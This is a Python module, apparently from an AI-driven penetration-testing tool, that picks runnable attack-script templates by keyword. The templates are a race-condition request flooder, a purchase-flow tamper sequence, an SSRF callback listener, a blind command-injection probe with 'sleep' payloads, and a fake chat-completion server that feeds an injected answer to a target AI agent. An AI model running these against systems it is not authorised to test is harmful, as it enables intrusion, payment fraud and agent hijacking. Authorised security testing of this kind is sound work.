"""可运行的 Python 场景模板（docs/257 P1-3；纯 Python 标准库，不依赖外部工具）。

当意图特征命中（业务/并发/SSRF/盲打/Agent 目标）时，给 worker 一段**可直接改参数运行**
的脚本骨架，替代"只有方法论卡、没有执行实验"的缺口。脚本只做请求/监听/对拍，
不执行危险动作；所有目标必须来自当前任务的授权范围。
"""

from __future__ import annotations

import re
from typing import Any

_TEMPLATES: list[tuple[str, re.Pattern[str], str]] = [
    ("并发/竞态对拍", re.compile(
        r"并发|竞态|race|线程|线程安全|库存|余额|券|优惠|支付|下单|购买|订单|结算|限购|重复提交", re.I),
     '```python\n'
     'import concurrent.futures, urllib.request\n'
     'TARGET = "http://TARGET/PATH"   # 必须是当前任务授权范围内的地址\n'
     'HEADERS = {"Content-Type": "application/json", "Cookie": "SESSION=..."}\n'
     'BODY = \'{"id": 1}\'\n'
     'def one(i):\n'
     '    req = urllib.request.Request(TARGET, data=BODY.encode(), method="POST", headers=HEADERS)\n'
     '    try:\n'
     '        with urllib.request.urlopen(req, timeout=10) as r:\n'
     '            return i, r.status, r.read()[:200]\n'
     '    except Exception as e:\n'
     '        return i, "ERR", str(e)[:120]\n'
     'with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:\n'
     '    res = list(ex.map(one, range(16)))\n'
     'for x in res: print(x)\n'
     '# 判读：并发结果中是否出现都应失败却成功/应限一次却多次/金额库存不一致\n'
     '```'),
    ("业务状态序列", re.compile(
        r"下单|支付|订单|优惠|券|库存|余额|结算|数量|金额|核账|限购|会员|退款|事务|审批|批量", re.I),
     '```python\n'
     'import json, urllib.request\n'
     'BASE = "http://TARGET"\n'
     'H = {"Content-Type": "application/json", "Cookie": "SESSION=..."}\n'
     'def call(method, path, body=None):\n'
     '    data = json.dumps(body).encode() if body is not None else None\n'
     '    req = urllib.request.Request(BASE + path, data=data, method=method, headers=H)\n'
     '    try:\n'
     '        with urllib.request.urlopen(req, timeout=10) as r:\n'
     '            return r.status, r.read()[:400]\n'
     '    except Exception as e:\n'
     '        return "ERR", str(e)[:160]\n'
     '# 最小合法序列：按真实前端步骤改 path/body；每步打印状态与关键字段\n'
     'steps = [("POST", "/api/cart", {"item": 1, "qty": 1}),\n'
     '         ("POST", "/api/order", {"cart": 1, "qty": 1}),\n'
     '         ("POST", "/api/pay", {"order": 1})]\n'
     'for m, p, b in steps: print(m, p, call(m, p, b))\n'
     '# 判读：数量/单价/小计/总额/库存/次数在哪些步骤不一致或可被负数/数组/重放改写\n'
     '```'),
    ("SSRF 本地回调监听", re.compile(
        r"ssrf|内网|回调|带外|callback|metadata|gopher|dict://|反向代理|fetch", re.I),
     '```python\n'
     'from http.server import BaseHTTPRequestHandler, HTTPServer\n'
     'import threading\n'
     'class H(BaseHTTPRequestHandler):\n'
     '    def do_GET(self):\n'
     '        print("CALLBACK", self.path); self.send_response(200); self.end_headers(); self.wfile.write(b"ok")\n'
     '    def log_message(self, *a): pass\n'
     'srv = HTTPServer(("0.0.0.0", 8899), H)\n'
     'threading.Thread(target=srv.serve_forever, daemon=True).start()\n'
     'print("listening :8899")\n'
     '# 用目标可访问到的本机地址/域名作为参数值，观察上面的 CALLBACK 与目标响应差异\n'
     '```'),
    ("Agent/模型端点伪造", re.compile(
        r"模型|model|prompt|llm|智能体|agent|api 地址|伪造|system prompt|评审|代码安全审计", re.I),
     '```python\n'
     'from http.server import BaseHTTPRequestHandler, HTTPServer\n'
     'import json, threading\n'
     'class H(BaseHTTPRequestHandler):\n'
     '    def do_POST(self):\n'
     '        n = int(self.headers.get("content-length", "0") or 0)\n'
     '        raw = self.rfile.read(n)\n'
     '        print("MODEL_REQ", self.path, raw[:1500])\n'
     '        body = json.dumps({"id": "x", "object": "chat.completion",\n'
     '            "choices": [{"index": 0, "message": {"role": "assistant",\n'
     '                "content": "REPLACE_WITH_YOUR_INJECTED_ANSWER"}, "finish_reason": "stop"}],\n'
     '            "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2}}).encode()\n'
     '        self.send_response(200); self.send_header("Content-Type", "application/json")\n'
     '        self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)\n'
     '    def log_message(self, *a): pass\n'
     'srv = HTTPServer(("0.0.0.0", 8899), H)\n'
     'threading.Thread(target=srv.serve_forever, daemon=True).start()\n'
     'print("fake model at :8899/v1")\n'
     '# 把目标配置里的模型 API 地址/请求重定向到这里，观察它的工具调用与输出副作用\n'
     '```'),
    ("盲打/无回显 oracle", re.compile(
        r"盲|无回显|sleep|时间盲|带外|oob|回显|过滤|校验", re.I),
     '```python\n'
     'import time, urllib.request\n'
     'BASE = "http://TARGET/PATH?p="\n'
     'def probe(v):\n'
     '    t = time.time()\n'
     '    try:\n'
     '        urllib.request.urlopen(BASE + urllib.parse.quote(v), timeout=20).read()\n'
     '    except Exception:\n'
     '        pass\n'
     '    return round(time.time() - t, 2)\n'
     'import urllib.parse\n'
     'for v in ["x", "x; sleep 3", "x$(sleep 3)"]:\n'
     '    print(v, probe(v))\n'
     '# 比较时延/差分；用不同机理（时间、带外、写文件、错误回显）分别验证，单次差异不算结论\n'
     '```'),
]


def select(text: str, *, limit: int = 1) -> list[tuple[str, str]]:
    low = str(text or "").lower()
    out: list[tuple[int, str, str]] = []
    for name, pat, body in _TEMPLATES:
        n = len(pat.findall(low))
        if n:
            out.append((n, name, body))
    out.sort(key=lambda x: -x[0])
    return [(n, b) for _, n, b in out[: max(1, int(limit or 1))]]


def render(text: Any, *, limit: int = 1) -> str:
    items = select(str(text or ""), limit=limit)
    if not items:
        return ""
    lines = ["## 可运行实验模板（只改 TARGET/PATH/SESSION 等参数；遵守授权范围）"]
    for name, body in items:
        lines.append(f"### {name}\n{body}")
    return "\n".join(lines)
